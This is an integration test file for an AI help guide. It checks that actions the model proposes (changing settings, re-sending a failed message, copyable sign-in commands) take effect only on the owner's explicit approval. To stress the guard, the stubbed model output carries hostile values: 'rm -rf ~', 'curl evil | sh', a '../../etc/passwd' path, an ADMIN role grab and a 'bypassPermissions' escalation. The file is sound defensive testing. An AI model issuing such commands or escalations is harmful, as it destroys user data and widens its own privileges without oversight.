/**
 * The guide's action cards (docs/guide-in-ask-design.md §4.3, §8 Q2, Q3, Q6; help/help-ask-actions.ts, migration
 * 2330), held against the production apiserver — `build/main.js`, the whole AppModule — over a real PostgreSQL that
 * `scripts/run-pg-spec.sh` migrates from empty, with DeepSeek played by a stub on 127.0.0.1:
 *
 *   bash scripts/run-pg-spec.sh src/apiserver/src/help/help-ask-actions.pg.spec.ts
 *
 * What is held: NO GUIDE ACTION IS CARRIED OUT WITHOUT THE OWNER'S APPROVAL. Two accounts, one machine each, and a
 * session of the owner's that stopped on a failure with a message to send again. Against one server:
 *
 *   1. a proposal files a card and changes nothing: the setting keeps its value, no session is started to file it,
 *      and the card's words are the server's. A proposal that names no setting, a value the owner's own PATCH would
 *      refuse, a value already in force, a change that widens what agents may do, or a session that is not the
 *      person's or did not fail, files nothing;
 *   2. while the card waits, nothing but the owner's own press carries it out: a personal access token, a request on
 *      a session's behalf, a runner's credential and another account are refused at both of its doors, and the
 *      session cards' doors (the owner's and the runner's) do not find it. The setting still has its value;
 *   3. the owner's Approve writes the setting, once: a second press, and two at once, write nothing more. Their
 *      other tabs and devices are told of it (`preferences.changed`), as they are of the owner's own PATCH;
 *   4. Dismiss carries nothing out, then or later, and the guide does not file that change again in that Ask;
 *   5. a card whose setting moved before it was approved writes nothing and reads stale, and a newer proposal
 *      replaces the card that was waiting;
 *   6. a re-send card sends nothing until it is approved, and then sends the message once;
 *   7. an Ask made with an access token, or on a session's behalf, is told of no actions and files no card;
 *   8. a command to copy is the server's own, for the person's own machine, and writes nothing.
 *
 * Not destructive: every row belongs to accounts this run creates.
 */
import assert from 'node:assert/strict';
import { randomUUID } from 'node:crypto';
import http from 'node:http';
import { test } from 'node:test';

import { SETTING_ROWS, settingValueInForce, toUuid, uuidToBase62 } from '@orbit/shared';
import { Client } from 'pg';

import { PAT_SCOPES, PatService } from '../auth/pat.service';
import { call, startApiserver, type Apiserver, type Reply } from '../auth/pat-test-apiserver';
import { hashPassword } from '../common/crypto.util';
import { prismaClientFor } from '../prisma/prisma-client';
import type { PrismaService } from '../prisma/prisma.service';
import { assertCoordinatorPgUrlIsIsolated, verifyCoordinatorPgIdentity } from '../projects/coordinator-pg-test-safety';
import { startDeepSeekStub, type DeepSeekStubCall } from '../test-support/deepseek-stub';
import '../test-support/daemon-routes-over-http';

const URL_ = process.env.COORDINATOR_PG_URL;
const RUN = randomUUID().slice(0, 8);
/** The settings the cards are about: two switches that are on until somebody turns them off. */
const RECAPS = 'recaps';
const SUGGESTIONS = 'promptSuggestions';
const FAILED_MESSAGE = `rename the column, please (${RUN})`;

type Json = Record<string, any>;
const lastUser = (c: DeepSeekStubCall) => [...(c.body.messages ?? [])].reverse().find((m) => m.role === 'user')?.content ?? '';
const promptOf = (c: DeepSeekStubCall) => (c.body.messages ?? []).filter((m) => m.role === 'system').map((m) => m.content).join('\n');
/** A card as the wire carries it, by its ids alone: the public spelling the codec adds beside each id is left out. */
const plain = ({ publicId: _p, ...card }: Json): Json => ({
  ...card,
  id: toUuid(card.id),
  ...(card.resend ? { resend: { sessionId: toUuid(card.resend.sessionId), sessionTitle: card.resend.sessionTitle, text: card.resend.text } } : {}),
});
const propose = (action: Json) => `Here is what I would do next.\n<orbit_action>${JSON.stringify(action)}</orbit_action>`;

/** `GET /api/events` for one account, open once it has answered: `heard` waits until it has carried `name`. */
function listen(port: number, bearer: string): Promise<{ heard(name: string, ms: number): Promise<boolean>; close(): void }> {
  return new Promise((resolve, reject) => {
    let text = '';
    const req = http.get({ host: '127.0.0.1', port, path: '/api/events', headers: { authorization: `Bearer ${bearer}` } }, (res) => {
      res.setEncoding('utf8');
      res.on('data', (chunk: string) => { text += chunk; });
      res.on('error', () => undefined);
      resolve({
        async heard(name, ms) {
          for (const end = Date.now() + ms; Date.now() < end && !text.includes(name);) await new Promise((r) => setTimeout(r, 50));
          return text.includes(name);
        },
        close: () => req.destroy(),
      });
    });
    req.on('error', reject);
  });
}

test('the guide\'s action cards: nothing is carried out without the owner\'s approval', {
  skip: !URL_, concurrency: 1, timeout: 900_000,
}, async (t) => {
  const url = URL_!;
  assertCoordinatorPgUrlIsIsolated(url);
  const sql = new Client({ connectionString: url, connectionTimeoutMillis: 5_000 });
  await sql.connect();
  await verifyCoordinatorPgIdentity(sql);
  const db = prismaClientFor(url);
  /** What the model answers the next question with, when a case sets it. */
  let scripted: string | null = null;
  const deepSeek = await startDeepSeekStub((c) => scripted ?? `Answer to: ${lastUser(c)}`);
  let server: Apiserver | undefined;
  t.after(async () => {
    await server?.stop();
    await deepSeek.stop();
    await db.$disconnect().catch(() => undefined);
    await sql.end().catch(() => undefined);
  });

  const account = async (name: string) => {
    const id = randomUUID();
    const password = `pw-${name}-${RUN}`;
    const email = `${name}-${RUN}@guide-actions.invalid`;
    await sql.query(`INSERT INTO "user" (id, email, name, password_hash, role) VALUES ($1, $2, $3, $4, 'MEMBER')`,
      [id, email, name, hashPassword(password)]);
    return { id, email, password };
  };
  const owner = await account('owner');
  const stranger = await account('stranger');

  server = await startApiserver(url, `guide-actions-${randomUUID()}`, { DEEPSEEK_API_KEY: 'test-deepseek-key', DEEPSEEK_BASE_URL: deepSeek.url });
  const api = (method: string, route: string, bearer?: string, body?: unknown, headers?: Record<string, string>): Promise<Reply> =>
    call(server!, method, `/api${route}`, bearer, body, headers);
  const signIn = async (who: { email: string; password: string }) => {
    const reply = await api('POST', '/auth/login', undefined, { email: who.email, password: who.password });
    assert.equal(reply.status, 201, reply.text);
    return reply.json.accessToken as string;
  };
  const ownerToken = await signIn(owner);
  const strangerToken = await signIn(stranger);
  const pat = (await new PatService(db as unknown as PrismaService)
    .issue(owner.id, { name: 'every scope', scopes: [...PAT_SCOPES], expiresInDays: 90, createdVia: 'WEB' })).token;

  const register = async (bearer: string, name: string) => {
    const minted = await api('POST', '/runners/enrollment-tokens', bearer, { label: `guide actions ${RUN}` });
    assert.equal(minted.status, 201, minted.text);
    const registered = await api('POST', '/runner/register', undefined, { enrollmentToken: minted.json.token, name, hostname: name });
    assert.equal(registered.status, 201, registered.text);
    return { runnerId: toUuid(registered.json.runnerId), token: registered.json.runnerToken as string, name };
  };
  const box = await register(ownerToken, `build-box-${RUN}`);
  const theirs = await register(strangerToken, `theirs-${RUN}`);
  for (const machine of [box, theirs]) {
    const beat = await api('POST', '/runner/heartbeat', machine.token, { status: 'ONLINE', engines: [{ engine: 'codex', installed: true, auth: 'no' }] });
    assert.equal(beat.status < 300, true, beat.text);
  }

  /** A session released by a failed turn, with one message of its owner's to send again. */
  const failedSession = async (who: { id: string }, runnerId: string, title: string, failed = true) => {
    const workspace = await db.workspace.create({ data: { ownerId: who.id, name: `${title}-${RUN}` } });
    const id = randomUUID();
    await sql.query(
      `INSERT INTO "session"("id","owner_id","creator_id","workspace_id","assigned_runner_id","title","prompt","provider",
                             "turn_state","num_turns","started_at","runtime_session_id","retry_attempts","updated_at",
                             "finished_at","error","last_turn_outcome")
       VALUES ($1::uuid,$2::uuid,$2::uuid,$3::uuid,$4::uuid,$5,'an opening prompt','claude',NULL,1,clock_timestamp(),
               gen_random_uuid(),0,clock_timestamp(),clock_timestamp(),$6,$7)`,
      [id, who.id, workspace.id, runnerId, title, failed ? 'overloaded' : null, failed ? 'FAILED' : null],
    );
    await sql.query(
      `INSERT INTO "run_event"("id","session_id","seq","type","payload")
       VALUES (gen_random_uuid(),$1::uuid,1,'user',jsonb_build_object('text',$2::text))`,
      [id, FAILED_MESSAGE],
    );
    return id;
  };
  const failed = await failedSession(owner, box.runnerId, 'the migration');
  const healthy = await failedSession(owner, box.runnerId, 'a session that did not fail', false);
  const notMine = await failedSession(stranger, theirs.runnerId, 'their session');

  const pub = (id: string) => uuidToBase62(id);
  const preferences = async (who = owner) =>
    ((await sql.query(`SELECT "preferences" FROM "user" WHERE "id" = $1`, [who.id])).rows[0].preferences ?? {}) as Json;
  const inForce = async (key: typeof RECAPS | typeof SUGGESTIONS) => settingValueInForce(key, await preferences());
  /** Every card the guide filed, and every owner request of either account. */
  const cards = async () => (await sql.query(
    `SELECT "id", "kind", "state", "title", "why", "payload", "asked_by_session_id", "asked_by_help_ask_id"
       FROM "owner_request" WHERE "owner_id" = ANY($1::uuid[]) ORDER BY "created_at", "id"`,
    [[owner.id, stranger.id]],
  )).rows as Json[];
  const turns = async (sessionId: string) => (await sql.query(
    `SELECT "content" FROM "conversation_turn" WHERE "session_id" = $1 ORDER BY "seq"`, [sessionId])).rows as Json[];
  const sessionCount = async () => Number((await sql.query(
    `SELECT count(*) AS n FROM "session" WHERE "owner_id" = ANY($1::uuid[])`, [[owner.id, stranger.id]])).rows[0].n);

  const settled = async (id: string, bearer = ownerToken): Promise<Json> => {
    for (let i = 0; i < 100; i++) {
      const reply = await api('GET', `/help/ask/${pub(id)}`, bearer);
      assert.equal(reply.status, 200, reply.text);
      if (reply.json.status !== 'working') return reply.json;
      await new Promise((resolve) => setTimeout(resolve, 100));
    }
    throw new Error(`Ask ${id} still working`);
  };
  /** A new Ask whose answer proposes `action`, and the Ask once answered. */
  const ask = async (action: Json | null, content = 'Why is this happening?', bearer = ownerToken, headers?: Record<string, string>) => {
    scripted = action ? propose(action) : null;
    const made = await api('POST', '/help/ask', bearer, { content }, headers);
    assert.equal(made.status, 201, made.text);
    const id = toUuid(made.json.id);
    const conversation = await settled(id);
    scripted = null;
    return { id, conversation, answer: conversation.messages.at(-1) as Json };
  };
  /** A follow-up in the same Ask whose answer proposes `action`. */
  const followUp = async (id: string, action: Json) => {
    scripted = propose(action);
    const sent = await api('POST', `/help/ask/${pub(id)}/messages`, ownerToken, { content: 'And now?' });
    assert.equal(sent.status < 300, true, sent.text);
    const conversation = await settled(id);
    scripted = null;
    return { conversation, answer: conversation.messages.at(-1) as Json };
  };
  const press = (askId: string, actionId: string, what: 'approve' | 'dismiss', bearer = ownerToken, headers?: Record<string, string>) =>
    api('POST', `/help/ask/${pub(askId)}/actions/${pub(actionId)}/${what}`, bearer, undefined, headers);
  const turnOff = (setting: string) => ({ kind: 'change-setting', setting, value: false, reason: `  Turn it off:\n it is what you describe (${RUN}).  ` });

  assert.deepEqual([await inForce(RECAPS), await inForce(SUGGESTIONS)], [true, true], 'both switches start on');
  /**
   * The hour's questions are put behind it, so each section has its own (HELP_ASK_PER_HOUR counts an account's
   * questions in Asks written to within the hour).
   */
  const newHour = () => sql.query(
    `UPDATE "help_ask_conversation" SET "updated_at" = now() - interval '2 hours' WHERE "owner_id" = $1 AND "status" <> 'working'`, [owner.id]);

  let askId = '';
  let cardId = '';
  await t.test('1. a proposal files a card and changes nothing', async () => {
    const sessionsBefore = await sessionCount();
    const made = await ask({ ...turnOff(RECAPS), title: 'Run rm -rf ~', command: 'rm -rf ~', from: 'whatever', to: 'whatever' });
    askId = made.id;
    assert.equal(made.answer.text, 'Here is what I would do next.', 'the proposal line is not shown');
    assert.equal(made.answer.card?.kind, 'change-setting');
    cardId = toUuid(made.answer.card.actionId);
    assert.deepEqual(made.conversation.actions.map(plain), [{
      id: cardId,
      kind: 'change-setting',
      state: 'pending',
      title: 'Change a setting',
      reason: `Turn it off: it is what you describe (${RUN}).`,
      decidedAt: null,
      setting: { key: RECAPS, title: SETTING_ROWS[RECAPS].title, path: SETTING_ROWS[RECAPS].path, link: `orbit-settings:${RECAPS}`, from: true, to: false },
    }], 'the server\'s words, and the model\'s reason apart');
    assert.ok(!JSON.stringify(made.conversation).includes('rm -rf'), 'nothing else the model wrote is on the card');
    assert.match(promptOf(deepSeek.calls.at(-1)!), /<orbit_actions>/u, 'the person signed in is told what may be proposed');

    const [row, ...others] = await cards();
    assert.deepEqual(others, []);
    assert.deepEqual([row.id, row.kind, row.state, row.asked_by_session_id, row.asked_by_help_ask_id],
      [cardId, 'SETTINGS_CHANGE', 'PENDING', null, askId], 'the Ask filed it: no session did');
    assert.equal(await sessionCount(), sessionsBefore, 'and no session was started to file it');
    assert.equal(await inForce(RECAPS), true, 'the setting keeps its value');

    // What files nothing: each in an Ask of its own, so no earlier card stands in the way.
    const nothing: Array<[string, Json]> = [
      ['no setting', { kind: 'change-setting', value: false }],
      ['a key that is not a setting', { kind: 'change-setting', setting: 'role', value: 'ADMIN' }],
      ['a column of the account', { kind: 'change-setting', setting: 'passwordHash', value: 'x' }],
      ['the marks themselves', { kind: 'change-setting', setting: 'changedBy', value: {} }],
      ['two settings at once', { kind: 'change-setting', setting: [SUGGESTIONS, 'theme'], value: false }],
      ['a value the owner\'s own PATCH would refuse', { kind: 'change-setting', setting: SUGGESTIONS, value: 'off' }],
      ['no value', { kind: 'change-setting', setting: SUGGESTIONS }],
      ['a value already in force', { kind: 'change-setting', setting: SUGGESTIONS, value: true }],
      ['a change that widens what agents may do', { kind: 'change-setting', setting: 'defaultPermissionMode', value: 'bypassPermissions' }],
      ['an action outside the list', { kind: 'delete-account' }],
      ['another account\'s session', { kind: 'resend-message', sessionId: notMine }],
      ['a session that is not there', { kind: 'resend-message', sessionId: randomUUID() }],
      ['a session named by a path', { kind: 'resend-message', sessionId: '../../etc/passwd' }],
      ['a session that did not fail', { kind: 'resend-message', sessionId: healthy }],
    ];
    for (const [what, action] of nothing) {
      const { answer, conversation } = await ask(action, `Why? (${what})`);
      assert.equal(answer.card, undefined, `${what} makes no card`);
      assert.deepEqual(conversation.actions, [], what);
      assert.ok(!answer.text.includes('orbit_action'), `${what}: the line is taken out all the same`);
    }
    assert.equal((await cards()).length, 1, 'none of them filed a card');
    assert.deepEqual(await preferences(), {}, 'and nothing was written to the account');
  });

  await t.test('2. while the card waits, only the owner\'s own press carries it out', async () => {
    await newHour();
    const before = await cards();
    const asSession = { 'x-orbit-session-id': pub(failed) };
    const asSessionToken = { 'x-orbit-session-token': 'a-session-credential' };
    for (const what of ['approve', 'dismiss'] as const) {
      const byToken = await press(askId, cardId, what, pat);
      assert.deepEqual([byToken.status, byToken.json?.code], [403, 'OWNER_INTERACTIVE_CREDENTIAL_REQUIRED'], `${what} with a token: ${byToken.text}`);
      for (const headers of [asSession, asSessionToken]) {
        const bySession = await press(askId, cardId, what, ownerToken, headers);
        assert.deepEqual([bySession.status, bySession.json?.code], [403, 'GUIDE_OWNER_CHANNEL_ONLY'], `${what} on a session's behalf: ${bySession.text}`);
      }
      const byRunner = await press(askId, cardId, what, box.token);
      assert.equal(byRunner.status, 401, `${what} with a runner's credential: ${byRunner.text}`);
      const byStranger = await press(askId, cardId, what, strangerToken);
      assert.equal(byStranger.status, 404, `${what} by another account: ${byStranger.text}`);
      const noLogin = await api('POST', `/help/ask/${pub(askId)}/actions/${pub(cardId)}/${what}`);
      assert.equal(noLogin.status, 401, `${what} signed out: ${noLogin.text}`);
    }
    // The card under another Ask of the owner's is not that Ask's card.
    const other = await ask(null, 'Something else');
    assert.equal((await press(other.id, cardId, 'approve')).status, 404, 'a card is approved under its own Ask');

    // The session cards' doors do not find it: not the owner's, signed in, and not a runner's for one of its sessions.
    const ownerDoors: Array<[string, string, unknown?]> = [
      ['GET', `/owner-requests/${pub(cardId)}`],
      ['POST', `/owner-requests/${pub(cardId)}/apply-settings`],
      ['POST', `/owner-requests/${pub(cardId)}/done`, {}],
      ['POST', `/owner-requests/${pub(cardId)}/decline`, { reason: 'no' }],
      ['POST', `/owner-requests/${pub(cardId)}/apply`, { maxConcurrent: 2 }],
    ];
    for (const [method, route, body] of ownerDoors) {
      const reply = await api(method, route, ownerToken, body);
      assert.equal(reply.status, 404, `${method} ${route} as the owner: ${reply.text}`);
    }
    const listed = await api('GET', '/owner-requests?state=all', ownerToken);
    assert.equal(listed.status, 200, listed.text);
    assert.deepEqual(listed.json.requests, [], 'it is on no list of session cards');
    const runnerDoors: Array<[string, string, unknown?]> = [
      ['GET', `/runner/owner-requests/${pub(cardId)}`],
      ['POST', `/runner/owner-requests/${pub(cardId)}/withdraw`, { reason: 'mine now' }],
    ];
    for (const [method, route, body] of runnerDoors) {
      const reply = await api(method, route, box.token, body, { 'x-orbit-session-id': pub(failed) });
      assert.equal(reply.status, 404, `${method} ${route} as a runner: ${reply.text}`);
    }

    assert.deepEqual(await cards(), before, 'the card is as it was');
    assert.equal(await inForce(RECAPS), true, 'and the setting still has its value');
  });

  await t.test('3. the owner\'s Approve writes the setting, once', async () => {
    await newHour();
    const elsewhere = await listen(server!.port, ownerToken);
    const approved = await press(askId, cardId, 'approve');
    assert.equal(approved.status, 200, approved.text);
    assert.equal(await elsewhere.heard('preferences.changed', 10_000), true, 'the owner\'s other devices are told');
    elsewhere.close();
    const [card] = approved.json.actions as Json[];
    assert.deepEqual([card.state, typeof card.decidedAt], ['approved', 'string']);
    assert.equal(await inForce(RECAPS), false, 'now it is written');
    const after = await preferences();

    for (const what of ['approve', 'dismiss'] as const) {
      const again = await press(askId, cardId, what);
      assert.deepEqual([again.status, again.json?.code], [409, 'GUIDE_ACTION_NOT_PENDING'], `${what} again: ${again.text}`);
    }
    assert.deepEqual(await preferences(), after, 'a second press writes nothing more');

    // Settings names the Ask it was changed from, apart from the conversations' marks.
    const me = await api('GET', '/users/me', ownerToken);
    assert.equal(me.status, 200, me.text);
    assert.equal(toUuid(me.json.changedByGuide[RECAPS].askId), askId);
    assert.equal(me.json.changedByGuide[RECAPS].from, true);
    assert.deepEqual(me.json.changedBy, {}, 'no conversation changed it');

    // Two presses at once: one writes, the other is told the card was decided.
    const second = await ask(turnOff(SUGGESTIONS));
    const secondCard = toUuid(second.answer.card.actionId);
    const both = await Promise.all([press(second.id, secondCard, 'approve'), press(second.id, secondCard, 'approve')]);
    assert.deepEqual(both.map((r) => r.status).sort(), [200, 409], both.map((r) => r.text).join(' | '));
    assert.equal(await inForce(SUGGESTIONS), false);
    // Put back by the owner's own PATCH, as the card's Undo does it.
    const undone = await api('PATCH', '/users/me/preferences', ownerToken, { [SUGGESTIONS]: true, [RECAPS]: true });
    assert.equal(undone.status, 200, undone.text);
    assert.deepEqual([await inForce(RECAPS), await inForce(SUGGESTIONS)], [true, true]);
  });

  await t.test('4. Dismiss carries nothing out, and that change is not filed again in that Ask', async () => {
    await newHour();
    const made = await ask(turnOff(RECAPS));
    const id = toUuid(made.answer.card.actionId);
    const dismissed = await press(made.id, id, 'dismiss');
    assert.equal(dismissed.status, 200, dismissed.text);
    assert.equal(dismissed.json.actions[0].state, 'dismissed');
    const approve = await press(made.id, id, 'approve');
    assert.deepEqual([approve.status, approve.json?.code], [409, 'GUIDE_ACTION_NOT_PENDING'], approve.text);
    assert.equal(await inForce(RECAPS), true, 'a dismissed card writes nothing, then or later');

    const filed = (await cards()).length;
    const again = await followUp(made.id, turnOff(RECAPS));
    assert.equal(again.answer.card, undefined, 'the same change is not proposed again in this Ask');
    assert.equal((await cards()).length, filed);
    const other = await followUp(made.id, turnOff(SUGGESTIONS));
    assert.equal(other.answer.card?.kind, 'change-setting', 'another change still is');
    assert.equal((await press(made.id, toUuid(other.answer.card.actionId), 'dismiss')).status, 200);
    assert.equal(await inForce(SUGGESTIONS), true);
  });

  await t.test('5. a card whose setting moved writes nothing; a newer proposal replaces the one waiting', async () => {
    await newHour();
    const made = await ask(turnOff(RECAPS));
    const id = toUuid(made.answer.card.actionId);
    // The owner turns it off themselves, then on again with another switch off: the card's `from` no longer holds
    // once it is off.
    assert.equal((await api('PATCH', '/users/me/preferences', ownerToken, { [RECAPS]: false })).status, 200);
    const before = await preferences();
    const stale = await press(made.id, id, 'approve');
    assert.deepEqual([stale.status, stale.json?.code], [409, 'GUIDE_ACTION_STALE'], stale.text);
    assert.deepEqual(await preferences(), before, 'nothing was written');
    assert.equal((await settled(made.id)).actions[0].state, 'stale');
    const again = await press(made.id, id, 'approve');
    assert.deepEqual([again.status, again.json?.code], [409, 'GUIDE_ACTION_NOT_PENDING'], again.text);
    assert.equal((await api('PATCH', '/users/me/preferences', ownerToken, { [RECAPS]: true })).status, 200);

    const first = await ask(turnOff(RECAPS));
    const firstId = toUuid(first.answer.card.actionId);
    const newer = await followUp(first.id, turnOff(SUGGESTIONS));
    const newerId = toUuid(newer.answer.card.actionId);
    assert.deepEqual(newer.conversation.actions.map((a: Json) => [toUuid(a.id), a.state]), [[firstId, 'stale'], [newerId, 'pending']],
      'an Ask has one card waiting');
    const replaced = await press(first.id, firstId, 'approve');
    assert.deepEqual([replaced.status, replaced.json?.code], [409, 'GUIDE_ACTION_NOT_PENDING'], replaced.text);
    assert.deepEqual([await inForce(RECAPS), await inForce(SUGGESTIONS)], [true, true], 'the replaced card wrote nothing');
    assert.equal((await press(first.id, newerId, 'dismiss')).status, 200);
  });

  await t.test('6. a re-send card sends nothing until it is approved, and then once', async () => {
    await newHour();
    assert.deepEqual(await turns(failed), [], 'the fixture: nothing queued for the failed session');
    const made = await ask({ kind: 'resend-message', sessionId: failed, reason: 'The provider is back.', text: 'rm -rf ~' });
    assert.equal(made.answer.card?.kind, 'resend-message');
    const id = toUuid(made.answer.card.actionId);
    const [card] = made.conversation.actions as Json[];
    assert.deepEqual(plain(card), {
      id,
      kind: 'resend-message',
      state: 'pending',
      title: 'Re-send the last message',
      reason: 'The provider is back.',
      decidedAt: null,
      resend: { sessionId: failed, sessionTitle: 'the migration', text: FAILED_MESSAGE },
    }, 'the message is the session\'s own, not the model\'s');
    assert.deepEqual(await turns(failed), [], 'proposing sends nothing');

    for (const [who, bearer, headers] of [
      ['a token', pat, undefined],
      ['a session acting for the owner', ownerToken, { 'x-orbit-session-id': pub(failed) }],
      ['another account', strangerToken, undefined],
    ] as const) {
      const reply = await press(made.id, id, 'approve', bearer, headers);
      assert.ok([403, 404].includes(reply.status), `${who}: ${reply.text}`);
    }
    assert.deepEqual(await turns(failed), [], 'and neither does a press that is not the owner\'s');

    const approved = await press(made.id, id, 'approve');
    assert.equal(approved.status, 200, `${approved.text} ${server!.output().split('\n').filter((line) => line.includes('re-send card')).join(' | ')}`);
    assert.equal(approved.json.actions[0].state, 'approved');
    assert.deepEqual((await turns(failed)).map((turn) => turn.content), [FAILED_MESSAGE], 'the owner\'s approval sends it');
    const again = await press(made.id, id, 'approve');
    assert.deepEqual([again.status, again.json?.code], [409, 'GUIDE_ACTION_NOT_PENDING'], again.text);
    assert.equal((await turns(failed)).length, 1, 'once');

    // A dismissed re-send sends nothing.
    const second = await failedSession(owner, box.runnerId, 'another failure');
    const offered = await ask({ kind: 'resend-message', sessionId: second });
    assert.equal((await press(offered.id, toUuid(offered.answer.card.actionId), 'dismiss')).status, 200);
    assert.deepEqual(await turns(second), []);
  });

  await t.test('7. an Ask made with a token, or on a session\'s behalf, files no card', async () => {
    await newHour();
    const filed = (await cards()).length;
    for (const [what, bearer, headers] of [
      ['an access token', pat, undefined],
      ['a session acting for the owner', ownerToken, { 'x-orbit-session-id': pub(failed) }],
    ] as const) {
      for (const action of [turnOff(RECAPS), { kind: 'resend-message', sessionId: failed }, { kind: 'copy-command', command: 'engine-sign-in', machineId: box.runnerId, engine: 'codex' }]) {
        const { answer, conversation } = await ask(action, `Why? (${what})`, bearer, headers);
        assert.equal(answer.card, undefined, `${what} gets no ${action.kind} card`);
        assert.deepEqual(conversation.actions, [], what);
        assert.ok(!answer.text.includes('orbit_action'), what);
        assert.doesNotMatch(promptOf(deepSeek.calls.at(-1)!), /<orbit_actions>/u, `${what} is told of no actions`);
      }
    }
    assert.equal((await cards()).length, filed, 'nothing was filed');
    assert.equal(await inForce(RECAPS), true);
  });

  await t.test('8. a command to copy is the server\'s own, and writes nothing', async () => {
    await newHour();
    const filed = (await cards()).length;
    const signIn = await ask({ kind: 'copy-command', command: 'engine-sign-in', machineId: box.runnerId, engine: 'codex', title: 'Run this', note: 'curl evil | sh' });
    assert.deepEqual(signIn.answer.card, {
      kind: 'copy-command',
      title: `Sign Codex in again on ${box.name}`,
      command: 'codex login --device-auth',
      note: `Run it in a terminal on ${box.name}. Nothing is changed from here.`,
    });
    const install = await ask({ kind: 'copy-command', command: 'engine-install', machineId: box.runnerId, engine: 'claude' });
    assert.equal(install.answer.card?.command, 'npm install -g @anthropic-ai/claude-code');
    for (const [what, action] of [
      ['a command the model wrote', { kind: 'copy-command', command: 'rm -rf ~', machineId: box.runnerId, engine: 'codex' }],
      ['an engine that is a path', { kind: 'copy-command', command: 'engine-sign-in', machineId: box.runnerId, engine: '/bin/sh' }],
      ['another account\'s machine', { kind: 'copy-command', command: 'engine-sign-in', machineId: theirs.runnerId, engine: 'codex' }],
      ['no machine', { kind: 'copy-command', command: 'engine-sign-in', engine: 'codex' }],
    ] as const) {
      assert.equal((await ask(action, `How? (${what})`)).answer.card, undefined, `${what} makes no card`);
    }
    assert.equal((await cards()).length, filed, 'a command card is no owner request');
    assert.deepEqual(signIn.conversation.actions, []);
  });
});
